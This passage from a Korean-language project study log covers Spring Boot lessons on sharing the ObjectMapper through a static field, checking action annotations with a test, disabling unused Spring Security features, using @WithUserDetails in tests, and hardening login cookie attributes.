127강은 스프링 부트의 것을 `AppConfig` 의 static 필드에 담아 두고 `Ut.json` 이 꺼내 쓰게 합니다(54강 `environment` 와 같은 "static 에 주입" 방식).

**바꾼 점**
- [`AppConfig`](https://github.com/zoek1211/auth/blob/095/src/main/java/com/back/global/app/AppConfig.java)
  — `private static ObjectMapper objectMapper` + `@Autowired setObjectMapper(...)` + `static getObjectMapper()`
- [`Ut`](https://github.com/zoek1211/auth/blob/095/src/main/java/com/back/standard/util/Ut.java)
  — `Ut.json` 의 `new ObjectMapper()` 제거, `AppConfig.getObjectMapper().writeValueAsString(...)` (그래서 `import com.back.global.app.AppConfig`)
- [`UtTest`](https://github.com/zoek1211/auth/blob/095/src/test/java/com/back/standard/util/UtTest.java)
  - 순수 단위 테스트 → `@SpringBootTest` (스프링이 떠야 `AppConfig` 에 `ObjectMapper` 가 들어온다)
  - t4 `AppConfig.getObjectMapper()` 가 스프링의 `ObjectMapper` 빈과 **같은 객체**

**핵심 코드**

```java
// AppConfig (095)
private static ObjectMapper objectMapper;

@Autowired // static 필드에는 직접 주입이 안 된다 → 인스턴스 세터가 static 필드에 옮겨 담는다 (54강)
public void setObjectMapper(ObjectMapper objectMapper) {
    AppConfig.objectMapper = objectMapper;
}

public static ObjectMapper getObjectMapper() {
    return objectMapper;
}
```

```java
// Ut.json (095)
public static String toString(Object object, String defaultValue) {
    try {
        // 주의: standard 패키지의 Ut 가 앱 설정 클래스(global.app.AppConfig)를 import 하게 됐다 → 127-2
        return AppConfig.getObjectMapper().writeValueAsString(object);
    } catch (JacksonException e) {
        return defaultValue;
    }
}
```

**실행 확인 — 설정이 적용되는지 실험**

`application.yaml` 에는 Jackson 설정이 하나도 없어서 그대로는 차이가 보이지 않습니다. 그래서 **설정을 하나 켠 실험 테스트**로 확인했습니다.

```java
// 실험용 (커밋하지 않음) — 이 테스트에서만 속성 이름을 snake_case 로
@SpringBootTest(properties = "spring.jackson.property-naming-strategy=SNAKE_CASE")
class UtJsonSpringSettingTest {
    @Autowired ObjectMapper springObjectMapper;

    @Test
    void t1() {
        RsData<Void> rsData = new RsData<>("401-1", "로그인 후 이용해주세요.");
        assertThat(springObjectMapper.writeValueAsString(rsData)).contains("\"result_code\""); // 컨트롤러 응답
        assertThat(Ut.json.toString(rsData)).contains("\"result_code\"");                   // 필터·시큐리티 응답
    }
}
```

![094 에서는 Ut.json 만 resultCode 그대로(실패), 095 에서는 result_code(통과). 커밋한 UtTest 4개 통과. 남은 문제: Ut 가 AppConfig 를 import](docs/images/ut-json-spring-object-mapper.png)

**코드 읽기 — 127강**
- **메모리를 아끼려는 게 아니다** (강의 노트). `ObjectMapper` 하나는 크지 않습니다. 목적은 **직렬화 규칙을 하나로** 맞추는 것입니다.
  컨트롤러 응답은 스프링 MVC 가 스프링의 `ObjectMapper` 로 만들고, 필터·시큐리티 응답은 `Ut.json` 이 만듭니다.
  둘이 다른 객체면, 나중에 `spring.jackson.*` 설정(날짜 형식, null 생략, 이름 규칙 등)을 추가했을 때 **필터 응답만** 옛 모양으로 남습니다. 위 실험이 그 상황입니다.
- **왜 실험 테스트를 커밋하지 않았나?** 프로퍼티가 다른 `@SpringBootTest` 는 **스프링 컨텍스트를 하나 더** 만듭니다.
  그런데 `AppConfig.objectMapper` 는 static, 즉 JVM 전체에 하나뿐입니다. 컨텍스트가 만들어질 때마다 세터가 불려 **나중에 만들어진 쪽이 덮어씁니다**.
  테스트 실행 순서에 따라, 기본 컨텍스트를 쓰는 다른 테스트가 snake_case `ObjectMapper` 를 받게 될 수 있습니다.
  "static 에 주입" 방식의 함정이라 실험만 하고, 커밋한 테스트는 "같은 객체인가"(t4) 로 대신했습니다.
- **`UtTest` 가 `@SpringBootTest` 가 된 것도 대가**입니다. 094 에서는 스프링 없이 돌던 테스트가, 이제는 스프링이 떠야 `ObjectMapper` 가 들어옵니다.
  스프링 없이 `Ut.json.toString` 을 부르면 `getObjectMapper()` 가 null 이라 **NPE** 가 납니다.
  094 에서 `catch (Exception e)` 대신 `JacksonException` 만 잡기로 한 덕분에 이 NPE 가 "null 반환" 으로 숨겨지지 않고 그대로 드러납니다.

**남은 문제** (127-2)
- `standard` 패키지의 `Ut` 가 앱의 설정 클래스 `com.back.global.app.AppConfig` 를 **import** 합니다.
  `standard` 는 "이 앱을 몰라서 다른 프로젝트에 그대로 가져갈 수 있는 코드" 인데(66강), 이제 `AppConfig` 없이는 컴파일되지 않습니다.

**확인**
- `./gradlew test` — 145개 통과 (+1, UtTest t4)
- 실험 테스트: 094 코드에서 실패, 095 코드에서 통과 (위 캡처) — 커밋하지 않음

## 096 · Ut 가 AppConfig 를 모르게 (AppConfig 가 넣어 준다)

> 변경분: [`095...096`](https://github.com/zoek1211/auth/compare/095...096) · 강의 127강 · 강사 [`127-2`](https://github.com/jhs512/p-14181-2/tree/127-2)

095 에서 `standard` 패키지의 `Ut` 가 `com.back.global.app.AppConfig` 를 import 했습니다. 127-2 는 **의존 방향을 뒤집습니다**.
`Ut.json` 은 `public static ObjectMapper objectMapper` 칸만 열어 두고, 앱을 아는 `AppConfig` 가 `@PostConstruct` 에서 그 칸을 채웁니다.

**바꾼 점**
- [`Ut`](https://github.com/zoek1211/auth/blob/096/src/main/java/com/back/standard/util/Ut.java) — `import ...AppConfig` 제거, `public static ObjectMapper objectMapper` 를 직접 사용
- [`AppConfig`](https://github.com/zoek1211/auth/blob/096/src/main/java/com/back/global/app/AppConfig.java) — `@PostConstruct postConstruct()` 에서 `Ut.json.objectMapper = objectMapper`
- [`UtTest`](https://github.com/zoek1211/auth/blob/096/src/test/java/com/back/standard/util/UtTest.java)
  - t4 `Ut.json.objectMapper` 가 스프링 빈과 같은 객체
  - t5 `standard` 패키지 소스에 `import com.back.`·`import org.springframework.` 이 없다 (먼저 써서 095 에서 실패 확인)

**핵심 코드**

```java
// Ut.json (096)
public static class json {
    // 밖에서 넣어 준다. Ut 는 누가 넣는지 모른다 (127-2)
    public static ObjectMapper objectMapper;

    public static String toString(Object object, String defaultValue) {
        try {
            return objectMapper.writeValueAsString(object); // 아무도 안 넣었으면 NPE — 숨기지 않는다
        } catch (JacksonException e) {
            return defaultValue;
        }
    }
}
```

```java
// AppConfig (096)
@PostConstruct // 이 빈의 주입(@Autowired 세터들)이 모두 끝난 뒤 스프링이 한 번 불러 준다
public void postConstruct() {
    Ut.json.objectMapper = objectMapper; // 앱을 아는 쪽이 앱을 모르는 쪽에 넣어 준다
}
```

**실행 확인**

![095 코드에서 UtTest t5 실패(AppConfig import) → 096 에서 Ut 의 import 는 jjwt·Jackson·JDK 뿐, AppConfig 가 Ut.json.objectMapper 를 채움, UtTest 5개 통과](docs/images/ut-json-inverted-dependency.png)

**코드 읽기 — 127-2강**
- **`standard` 는 스프링을 몰라야 한다** (강의 노트: "재활용성이 높아집니다"). `Ut` 를 다른 프로젝트에 복사해도,
  그 프로젝트에 `com.back.global.app.AppConfig` 가 없으면 095 의 `Ut` 는 컴파일조차 되지 않습니다.
  096 의 `Ut` 는 jjwt·Jackson 만 있으면 컴파일되고, 쓰는 쪽이 `Ut.json.objectMapper = ...` 한 줄로 연결합니다.
- **의존 방향**: 095 는 `standard → global`(유틸이 앱을 안다), 096 은 `global → standard`(앱이 유틸을 안다)만 있습니다.
  "구체적인 것(앱 설정)이 일반적인 것(유틸)을 알고, 반대는 모르게" 가 기본 원칙입니다. t5 가 이 규칙을 지켜 줍니다.
- **왜 세터가 아니라 `@PostConstruct` 에서?** 세터 안에서 바로 `Ut.json.objectMapper = objectMapper` 를 해도 동작은 같습니다.
  강사 코드처럼 "AppConfig 자신의 준비(주입)가 다 끝난 뒤, 바깥에 나눠 주는 일" 을 한 곳에 모아 두는 쪽을 따랐습니다.
- **`public static` 필드는 아무나 바꿀 수 있다**는 단점이 남습니다. 테스트에서 바꾸면 다른 테스트에 영향을 줍니다(095 의 실험을 커밋하지 않은 이유와 같음).
  학습 범위에서는 강사 코드대로 두고, 바꾸는 곳은 `AppConfig` 한 곳뿐임을 주석으로 남겼습니다.

**확인**
- `./gradlew test` — 146개 통과 (+1, UtTest t5)
- bootRun → curl 응답은 093 과 같음 (오류 JSON 모양 변화 없음)

## 097 · 액션 @Operation·@Transactional 점검을 테스트로

> 변경분: [`096...097`](https://github.com/zoek1211/auth/compare/096...097) · 강의 128강 · 강사 [`128`](https://github.com/jhs512/p-14181-2/tree/128)

128강은 "주기적으로 액션 메서드에 `@Transactional`·`@Operation` 을 점검하라" 입니다. 강사 코드는 이 시점에 빠져 있던 `@Operation` 7개를 채웁니다.
이 저장소는 처음부터 모든 액션에 둘 다 달아 두었기 때문에 채울 곳이 없었습니다. 그래서 **점검을 사람 대신 테스트가 하도록** 만들었습니다.

**규칙** (강의 노트)

| 액션이 하는 일 | `@Transactional` |
|---|---|
| DB 쓰기·수정·삭제가 하나라도 있음 | `@Transactional` |
| DB 조회만 | `@Transactional(readOnly = true)` |
| DB 를 안 씀 (예: 로그아웃 = 쿠키 삭제뿐) | 없음 |

`@Operation` 은 무조건 답니다.

**바꾼 점**
- [`ActionAnnotationRuleTest`](https://github.com/zoek1211/auth/blob/097/src/test/java/com/back/global/web/ActionAnnotationRuleTest.java) (새 파일)
  - 스프링 MVC 가 실제로 등록한 매핑(`RequestMappingHandlerMapping`)에서 `com.back` 의 액션만 골라 검사합니다
  - t1 모든 액션에 `@Operation` / t2 GET 액션에 `@Transactional` 이 있으면 `readOnly = true`
- `@Operation` 요약 문구 2개를 강사 코드에 맞춤: 가입(`"회원가입"` → `"가입"`), 관리자 글 수(`"글 수"` → `"전체 글 개수"`)
- [`UtTest`](https://github.com/zoek1211/auth/blob/097/src/test/java/com/back/standard/util/UtTest.java) t4 를 **순서와 상관없이 통과하도록** 고침 (아래 "진행 중 발견")

**핵심 코드**

```java
// ActionAnnotationRuleTest (097)
@Autowired
@Qualifier("requestMappingHandlerMapping")
private RequestMappingHandlerMapping handlerMapping; // URL ↔ 액션 메서드 목록을 가진 스프링 MVC 의 빈

@Test
void t1() {
    List<String> missing = handlerMapping.getHandlerMethods().values().stream()
            .filter(hm -> hm.getBeanType().getPackageName().startsWith("com.back")) // springdoc 등 라이브러리 엔드포인트 제외
            .filter(hm -> !hm.hasMethodAnnotation(Operation.class))
            .map(hm -> hm.getBeanType().getSimpleName() + "#" + hm.getMethod().getName())
            .toList();

    assertThat(missing).as("@Operation 이 없는 액션").isEmpty();
}
```

**실행 확인**

일부러 두 곳을 어긴 뒤 실행해 테스트가 잡아내는 것을 확인했습니다(실험 뒤 `git checkout` 으로 되돌림).

![어긴 두 액션을 이름으로 알려 주며 실패, 되돌리면 통과. 현재 액션 19개의 HTTP 메서드와 @Transactional 상태](docs/images/action-annotation-rule.png)

![Swagger UI — 모든 액션에 요약, 가입·전체 글 개수는 강사 문구로](docs/images/swagger-v7-operations.png)

**코드 읽기 — 128강**
- **왜 readOnly 인가**. `readOnly = true` 이면 JPA 가 변경 감지(더티 체킹)를 위한 스냅샷을 만들지 않고 flush 도 하지 않습니다.
  실수로 엔티티를 바꿔도 DB 에 반영되지 않습니다. 성능과 "이 액션은 읽기만 한다" 는 의도 표시, 두 가지를 얻습니다.
- **로그인이 POST 인데 readOnly 인 이유**: 로그인은 회원을 **조회**해 비밀번호를 비교하고 토큰을 만들 뿐, DB 에 쓰지 않습니다.
  그래서 t2 는 "GET 이면 readOnly" 만 검사하고 "POST 면 readOnly 가 아니어야 한다" 는 검사하지 않습니다(HTTP 메서드만으로는 DB 쓰기를 알 수 없음).
- **"주기적으로 점검" 을 테스트로 바꾸면** 사람이 잊어도 `./gradlew test` 가 알려 줍니다. 컨트롤러를 새로 만들어도 이 테스트를 고칠 필요가 없습니다.

**진행 중 발견 — static 칸과 테스트 컨텍스트 여러 개**

이 테스트 클래스를 추가하자 096 에서 통과하던 `UtTest` t4(`Ut.json.objectMapper` 가 스프링 빈과 **같은 객체**)가 실패했습니다.

| 원인 | |
|---|---|
| 테스트 컨텍스트 | 설정이 다른 `@SpringBootTest` 마다 컨텍스트가 따로 만들어집니다. 이 저장소에는 `@AutoConfigureMockMvc` 가 있는 것과 없는 것, **2개** |
| `Ut.json.objectMapper` | static = JVM 에 **하나**. 컨텍스트가 만들어질 때마다 `AppConfig.postConstruct()` 가 덮어씁니다 → **나중에 만들어진 컨텍스트**의 것이 남습니다 |
| 왜 이제야 | 테스트 클래스가 늘어 실행 순서가 바뀌었습니다. 096 의 t4 는 순서 덕에 통과하고 있었을 뿐입니다 |

t4 를 두 가지 확인으로 바꿨습니다. ① 지금 들어 있는 `ObjectMapper` 는 **스프링 부트가 만든 것**이다(부트의 `JacksonComponentModule` 이 등록되어 있음. `new ObjectMapper()` 에는 등록된 모듈이 없다).
② `appConfig.postConstruct()` 를 부른 직후에는 이 컨텍스트의 빈과 **같은 객체**다.
> **정정 (101)**: ② 도 틀린 확인이었습니다. `postConstruct()` 가 넘기는 `AppConfig.objectMapper` **역시 static** 이라, 다시 불러도 "나중에 만들어진 컨텍스트의 것" 이 들어갑니다.
> 101 에서 테스트 순서가 또 바뀌자 실패했고, ② 를 "`Ut.json.objectMapper` 와 `AppConfig.getObjectMapper()` 가 같은 객체"(= AppConfig 가 받은 것을 그대로 넘겼다)로 바꿨습니다.
실제 앱은 컨텍스트가 하나라 문제가 없습니다. 하지만 "static 에 주입" 방식(54·127강)은 테스트에서 이런 식으로 드러난다는 것을 기억해 둘 만합니다.

**확인**
- `./gradlew test` — 148개 통과 (+2)
- bootRun → Swagger UI (위 캡처)

## 098 · REST API 에서 안 쓰는 시큐리티 기능 끄기

> 변경분: [`097...098`](https://github.com/zoek1211/auth/compare/097...098) · 강의 129강 · 강사 [`129`](https://github.com/jhs512/p-14181-2/tree/129)

필수는 아니지만, 쓰지 않는 기능을 **명시적으로 끄면** 설정만 읽어도 "이 서버는 무엇을 안 쓰는가" 가 보입니다(강의 제목).
폼 로그인·시큐리티 기본 로그아웃·HTTP Basic·세션 관리를 끕니다.

**바꾼 점**
- [`SecurityConfig`](https://github.com/zoek1211/auth/blob/098/src/main/java/com/back/global/security/SecurityConfig.java) — `formLogin`·`logout`·`httpBasic`·`sessionManagement` 를 `disable`, 각각 왜 안 쓰는지 주석
- [`SecurityConfigTest`](https://github.com/zoek1211/auth/blob/098/src/test/java/com/back/global/security/SecurityConfigTest.java)
  - t19 `/logout`(GET·POST) → 404, `Location` 없음 (먼저 써서 097 에서 **302 → /login?logout** 으로 실패 확인)
  - t20 `Authorization: Basic ...` → 필터가 401-2, `WWW-Authenticate` 없음 (097 에서도 통과 — 원래 꺼져 있었다는 확인)
  - t21 **남은 문제** 고정: 익명 요청이 막히면 여전히 세션이 생긴다

**핵심 코드**

```java
// SecurityConfig (098)
.csrf(AbstractHttpConfigurer::disable)
.formLogin(AbstractHttpConfigurer::disable)         // 우리 로그인은 POST /api/v1/members/login (JSON)
.logout(AbstractHttpConfigurer::disable)            // 우리 로그아웃은 DELETE /api/v1/members/logout
.httpBasic(AbstractHttpConfigurer::disable)         // 우리는 Bearer apiKey·JWT
.sessionManagement(AbstractHttpConfigurer::disable) // 로그인 상태를 세션이 아니라 요청마다 토큰으로 확인
```

**실행 확인**

![필터 체인에서 LogoutFilter·DisableEncodeUrlFilter 가 빠짐, /logout 은 302 → 404, 익명 401 에는 여전히 JSESSIONID](docs/images/security-disable-unused.png)

**코드 읽기 — 129강**

| 기능 | 097 에서 실제로 켜져 있었나 | 끄면 |
|---|---|---|
| `formLogin` | 아니오 — 직접 만든 체인(`SecurityFilterChain` 빈)에서는 부르지 않으면 꺼져 있다 | 변화 없음 (가독성) |
| `httpBasic` | 아니오 — 같은 이유 | 변화 없음 (가독성, t20) |
| `logout` | **예** — 스프링 부트가 주는 `HttpSecurity` 에 기본으로 들어 있다 | `LogoutFilter` 가 빠짐 → `/logout` 이 302 → 404 (t19) |
| `sessionManagement` | **예** — 기본 포함 | `DisableEncodeUrlFilter` 등이 빠짐 |

- **시큐리티 기본 로그아웃이 왜 문제였나**: `/logout` 요청을 `LogoutFilter` 가 가로채 세션을 비우고 `/login?logout` 으로 보냈습니다.
  우리 앱에는 그런 페이지가 없고, 우리 로그아웃(쿠키 삭제)과도 무관합니다. CSRF 를 꺼 두면(98강) **GET** 으로도 동작했습니다.
- **`sessionManagement` 를 꺼도 세션이 생긴다** (t21). 세션을 만드는 것은 `RequestCache` 입니다. 인증이 필요한 곳에서 익명 요청을 막을 때,
  "로그인하고 돌아올 원래 요청" 을 세션에 저장해 둡니다(폼 로그인용 기능). `sessionManagement` 는 세션을 **관리**하는 기능(세션 고정 공격 방어 등)이라 별개입니다.
  없애려면 `.requestCache(AbstractHttpConfigurer::disable)` 나 `sessionCreationPolicy(STATELESS)` 를 써야 하지만, 강사 코드에도 없고 강의 범위 밖이라 "남은 문제" 로 둡니다.

**남은 문제**
- 익명 요청이 막히면 `JSESSIONID` 가 생깁니다 (위, t21).

**확인**
- `./gradlew test` — 151개 통과 (+3)
- bootRun → curl (위 캡처), 필터 목록은 `FilterChainProxy` 에서 꺼내 확인

## 099 · CustomUserDetailsService + @WithUserDetails (관리자 테스트)

> 변경분: [`098...099`](https://github.com/zoek1211/auth/compare/098...099) · 강의 130강 · 강사 [`130`](https://github.com/jhs512/p-14181-2/tree/130), [`130-2`](https://github.com/jhs512/p-14181-2/tree/130-2)

테스트마다 반복되던 "회원 조회 → apiKey → `Authorization: Bearer ...` 헤더" 를 `@WithUserDetails("admin")` 한 줄로 바꿉니다.
그런데 그 한 줄만 붙이면 실패합니다(강사 `130`). `@WithUserDetails` 는 **`UserDetailsService` 빈에게** 회원을 물어보는데, 우리 회원을 아는 빈이 없기 때문입니다.
`CustomUserDetailsService` 를 만들어 해결합니다(강사 `130-2`). 이 저장소는 커밋마다 테스트가 통과해야 하므로 둘을 한 커밋으로 하고, 실패는 실행 캡처로 남깁니다.

**바꾼 점**
- [`CustomUserDetailsService`](https://github.com/zoek1211/auth/blob/099/src/main/java/com/back/global/security/CustomUserDetailsService.java) (새 파일)
  — `loadUserByUsername(username)`: `memberService.findByUsername` → `SecurityUser(id, username, name, 권한)`, 없으면 `UsernameNotFoundException`
- [`Member`](https://github.com/zoek1211/auth/blob/099/src/main/java/com/back/domain/member/member/entity/Member.java) — `getAuthorities()` (관리자면 `ROLE_ADMIN`)
- [`CustomAuthenticationFilter`](https://github.com/zoek1211/auth/blob/099/src/main/java/com/back/global/security/CustomAuthenticationFilter.java) — 118강에 필터 안에 있던 권한 계산을 `member.getAuthorities()` 로
- 테스트
  - [`ApiV1AdmMemberControllerTest`](https://github.com/zoek1211/auth/blob/099/src/test/java/com/back/domain/member/member/controller/ApiV1AdmMemberControllerTest.java) t1 — `@WithUserDetails("admin")`, 헤더 제거
  - [`CustomUserDetailsServiceTest`](https://github.com/zoek1211/auth/blob/099/src/test/java/com/back/global/security/CustomUserDetailsServiceTest.java) (새 파일)
    t1 `UserDetailsService` 빈은 우리 것 / t2 필터와 같은 모양의 `SecurityUser` / t3 없는 회원 → 예외
  - `MemberTest` t2 — `getAuthorities()`

**핵심 코드**

```java
// ApiV1AdmMemberControllerTest.t1 (099)
@Test
@WithUserDetails("admin") // "admin 으로 이미 인증된 상태" 로 실행
void t1() throws Exception {
    mvc.perform(get("/api/v1/adm/members")) // 098 까지: .header("Authorization", "Bearer " + apiKeyOf("admin"))
    ...
}
```

```java
// CustomUserDetailsService (099)
@Service
@RequiredArgsConstructor
public class CustomUserDetailsService implements UserDetailsService {
    private final MemberService memberService;

    @Override
    public UserDetails loadUserByUsername(String username) throws UsernameNotFoundException {
        Member member = memberService.findByUsername(username)
                .orElseThrow(() -> new UsernameNotFoundException("사용자를 찾을 수 없습니다."));

        // 필터가 SecurityContext 에 넣는 것과 같은 모양 → rq.getActor() 가 똑같이 복원 (123강)
        return new SecurityUser(member.getId(), member.getUsername(), member.getName(), member.getAuthorities());
    }
}
```

```java
// Member (099) — 권한 규칙을 필터에서 엔티티로 (필터·UserDetailsService 공용)
public Collection<? extends GrantedAuthority> getAuthorities() {
    return getAuthoritiesAsStringList().stream().map(SimpleGrantedAuthority::new).toList();
}

private List<String> getAuthoritiesAsStringList() {
    List<String> authorities = new ArrayList<>();
    if (isAdmin()) authorities.add("ROLE_ADMIN");
    return authorities;
}
```

**실행 확인**

![130 상태: @WithUserDetails("admin") 이 user not found — 부트 기본 InMemoryUserDetailsManager 때문. 099: 관리자 테스트·UserDetailsService 테스트 통과, 랜덤 비밀번호 경고 사라짐](docs/images/with-user-details.png)

(캡처의 "generated security password" 는 로컬 실행 때마다 새로 만들어지는 랜덤 값입니다.)

**코드 읽기 — 130강**
- **`@WithUserDetails` 는 어떻게 동작하나**
  1. 테스트 메서드 실행 전에 `UserDetailsService` 빈의 `loadUserByUsername("admin")` 을 부른다
  2. 돌려받은 `UserDetails` 로 인증 객체를 만들어 **테스트용 SecurityContext** 에 넣는다
  3. MockMvc 요청이 시큐리티 체인에 들어가면 이 컨텍스트로 시작한다. 우리 필터는 `Authorization` 헤더·쿠키가 없으니 **그냥 통과**(110강)하고, 인가 필터는 "admin 인증됨" 을 본다
  4. 컨트롤러의 `rq.getActor()` 는 `SecurityContext` 의 `SecurityUser` 로부터 회원을 복원한다
- **123강이 먼저였던 이유**: 122강처럼 회원이 `Rq.actor` 필드에 있었다면, 필터를 건너뛰는 `@WithUserDetails` 에서는 아무도 `setActor` 를 부르지 않아 **actor 가 null** 이었을 것입니다.
  `SecurityContext` 를 유일한 출처로 만든 덕분에 테스트가 컨텍스트만 채워 주면 컨트롤러까지 그대로 동작합니다.
- **왜 처음엔 "user not found" 였나**: `UserDetailsService` 빈이 없으면 스프링 부트가 `InMemoryUserDetailsManager`(회원 `user` 하나, 실행마다 랜덤 비밀번호)를 대신 만듭니다.
  그 명부에 `admin` 이 없으니 실패했습니다. 우리 빈을 등록하면 부트의 것은 물러납니다(t1, 시작 로그).
- **`UserDetailsService` 의 원래 역할**(강의 노트): 폼 로그인에서 "이 아이디가 우리 회원인가?" 를 찾아 주는 **회원 명부 선생님**. 시큐리티는 받은 비밀번호와 입력값을 비교합니다.
  우리는 인증을 필터(apiKey·JWT)가 하므로 실제 요청에서는 쓰이지 않고, **테스트에서 인증 상태를 만드는 통로**로만 씁니다.
- **인증 방식 자체를 검증하는 테스트에는 쓰지 않는다**: `@WithUserDetails` 는 필터의 인증을 **건너뛴** 상태입니다. apiKey·JWT·쿠키·재발급을 검증하는 테스트(필터, 401-2·401-3 등)는 헤더를 그대로 씁니다.

**확인**
- `./gradlew test` — 155개 통과 (+4)
- bootRun → 시작 로그에서 `customUserDetailsService` 사용 확인, 관리자 API 는 apiKey 헤더로 그대로 200 (curl)

## 100 · 나머지 테스트에도 @WithUserDetails

> 변경분: [`099...100`](https://github.com/zoek1211/auth/compare/099...100) · 강의 130강 · 강사 [`130-3`](https://github.com/jhs512/p-14181-2/tree/130-3)

099 의 방식을 글·댓글·회원·관리자 테스트에 넓힙니다. 기준은 하나입니다.
**"그 회원으로 행동하기만 하면 되는 테스트"** 는 `@WithUserDetails`, **"인증 방식 자체를 검증하는 테스트"** 는 헤더·쿠키를 그대로 둡니다.

**바꾼 점** (테스트 19개, 테스트 수는 그대로 155)

| 파일 | `@WithUserDetails` 로 바꾼 테스트 |
|---|---|
| [`ApiV1AdmMemberControllerTest`](https://github.com/zoek1211/auth/blob/100/src/test/java/com/back/domain/member/member/controller/ApiV1AdmMemberControllerTest.java) | t2·t5 `admin`, t3·t4 `user1`(권한 없음 403-1) — `apiKeyOf()` 도우미 삭제 |
| [`ApiV1MemberControllerTest`](https://github.com/zoek1211/auth/blob/100/src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java) | t8 내 정보 `user1` |
| [`ApiV1AdmPostControllerTest`](https://github.com/zoek1211/auth/blob/100/src/test/java/com/back/domain/post/post/controller/ApiV1AdmPostControllerTest.java) | t1 글 수 `admin` |
| [`ApiV1PostControllerTest`](https://github.com/zoek1211/auth/blob/100/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java) | t1·t7·t8·t9 작성, t2 수정·t3 삭제(작성자 `user1`), t16·t18 남의 글(`user2`) |
| [`ApiV1PostCommentControllerTest`](https://github.com/zoek1211/auth/blob/100/src/test/java/com/back/domain/post/postComment/controller/ApiV1PostCommentControllerTest.java) | t3 삭제·t4 수정(댓글 작성자 `user1`), t5 작성, t9·t10 남의 댓글(`user1`) |

- "작성자의 apiKey 로" 요청하던 테스트(글·댓글 수정·삭제)는 작성자를 `user1` 로 고정하는 대신, **그 전제를 테스트 안에서 확인**합니다
  (`assertThat(post.getAuthor().getUsername()).isEqualTo("user1")`). 샘플 데이터가 바뀌면 이 줄이 먼저 알려 줍니다.

**그대로 둔 테스트** — 필터를 지나야 의미가 있다

| 무엇을 검증하나 | 예 |
|---|---|
| 인증 수단·우선순위 | 헤더 vs 쿠키(51강), `Bearer {apiKey} {accessToken}` 의 토큰 우선(81강), 쿠키 accessToken 만(122강) |
| 인증 실패 | 401-2(Bearer 형식 아님), 401-3(없는 apiKey) |
| 재발급 | 무효 토큰 + apiKey → 새 토큰 헤더·쿠키(88강) |
| "인증 수단의 주인 = 작성자" | 글 t10·댓글 t6 (apiKey 주인), 글 t23·t24 (토큰 주인) |
| 흐름 | 가입 → 로그인 → 받은 apiKey 로 글 작성, 로그인 쿠키 → 내 정보 |
| 관리자 글 수 t2 | 일반 회원 403-1 과 비로그인 401-1 을 한 테스트에서 비교 |

**핵심 코드**

```java
// ApiV1PostControllerTest.t2 (100)
@Test
@DisplayName("글 수정")
@WithUserDetails("user1") // 130-3: 인증 헤더 대신 "이미 인증된 상태"
void t2() throws Exception {
    int id = 1;
    Post post = postService.findById(id).get();
    // 27강: 수정은 작성자 본인만 → 아래 @WithUserDetails("user1") 이 작성자 본인이라는 전제를 확인
    assertThat(post.getAuthor().getUsername()).isEqualTo("user1");

    mvc.perform(put("/api/v1/posts/" + id)  // 099 까지: .header("Authorization", "Bearer " + actorApiKey)
                    .contentType(MediaType.APPLICATION_JSON)
                    .content(...))
    ...
}
```

**실행 확인**

![파일별 @WithUserDetails 와 헤더·쿠키 테스트 수, 전체 155개 통과, 바꾼 모양과 그대로 둔 기준](docs/images/with-user-details-rest.png)

**코드 읽기 — 130강**
- **보일러플레이트가 줄면 테스트의 주제가 보인다**. "글 수정" 테스트의 주제는 수정 결과인데, 앞의 세 줄(회원 조회·apiKey·헤더)은 주제와 무관한 준비였습니다.
- **`@WithUserDetails` 는 필터를 건너뛴다**. 그래서 이것만 쓰면 apiKey·JWT 인증이 고장 나도 테스트가 통과할 수 있습니다.
  인증 방식을 검증하는 테스트를 헤더·쿠키 그대로 남겨 두는 이유입니다(위 표). 둘이 역할을 나눠 맡는 셈입니다.
- **권한(인가) 테스트는 바꿔도 된다**: "user1 이 관리자 API 에 오면 403" 은 인증 방식과 상관없이 **누구인가**만 중요합니다.
  `SecurityContext` 에 `user1`(권한 없음)이 있으면 시큐리티가 막는지를 보는 것이라 `@WithUserDetails("user1")` 로 충분합니다.

**확인**
- `./gradlew test` — 155개 통과 (테스트 수 변화 없음)

## 101 · 쿠키 Secure·SameSite=Strict·Max-Age=1년

> 변경분: [`100...101`](https://github.com/zoek1211/auth/compare/100...101) · 강의 131강 · 강사 [`131`](https://github.com/jhs512/p-14181-2/tree/131)

`Rq.setCookie` 한 곳에 쿠키 속성 네 가지를 더합니다. 로그인 쿠키, 재발급 쿠키, 로그아웃(삭제) 쿠키가 모두 이 메서드를 거치므로 한 번에 바뀝니다(59강의 설계 덕분).

| 속성 | 값 | 왜 |
|---|---|---|
| `Domain` | `localhost` | 이 도메인(포트 무관)으로 가는 요청에만 붙는다 |
| `Secure` | (켜짐) | HTTPS 로만 보낸다 — 도청 방지. 단, 브라우저·curl·Postman 은 `http://localhost` 를 예외로 안전하게 친다 |
| `SameSite` | `Strict` | 다른 사이트에서 시작된 요청에는 싣지 않는다 — CSRF 방어(98강 표). 브라우저 기본값은 `Lax` |
| `Max-Age` | 1년(`31536000`초) | 100 까지는 세션 쿠키 → 브라우저를 닫으면 로그인이 풀렸다 |

**바꾼 점**
- [`Rq.setCookie`](https://github.com/zoek1211/auth/blob/101/src/main/java/com/back/global/rq/Rq.java) — `setDomain("localhost")`, `setSecure(true)`, `setAttribute("SameSite", "Strict")`, 값이 있으면 `setMaxAge(1년)` 없으면 `0`
- [`SecurityConfig`](https://github.com/zoek1211/auth/blob/101/src/main/java/com/back/global/security/SecurityConfig.java) — CSRF 를 끈 근거 주석에 "131강부터 SameSite=Strict 명시"
- 테스트
  - `RqTest` t8 — 1년 쿠키, 네 쿠키 모두 Path·Domain·Secure·HttpOnly·SameSite (먼저 써서 100 에서 **-1(세션 쿠키)** 로 실패 확인)
  - `ApiV1MemberControllerTest` t4 로그인 쿠키 2개의 속성 + `Set-Cookie` 헤더 문자열, t16 로그아웃 쿠키의 Domain·Secure·SameSite
  - `UtTest` t4 — 097 에서 고친 확인이 또 순서에 따라 실패해 다시 고침 (아래 "진행 중 발견")

**핵심 코드**

```java
// Rq.setCookie (101)
Cookie cookie = new Cookie(name, value);
cookie.setPath("/");
cookie.setHttpOnly(true);
cookie.setDomain("localhost");             // 131강
cookie.setSecure(true);                    // 131강: HTTPS 로만 (localhost 는 예외)
cookie.setAttribute("SameSite", "Strict"); // 131강: 다른 사이트발 요청에는 안 실림

if (value.isBlank()) cookie.setMaxAge(0);    // 지우기 (55·59강)
else cookie.setMaxAge(60 * 60 * 24 * 365);   // 131강: 1년. 쿠키 수명 ≠ 토큰 수명(20분)

resp.addCookie(cookie);
```

**실행 확인**

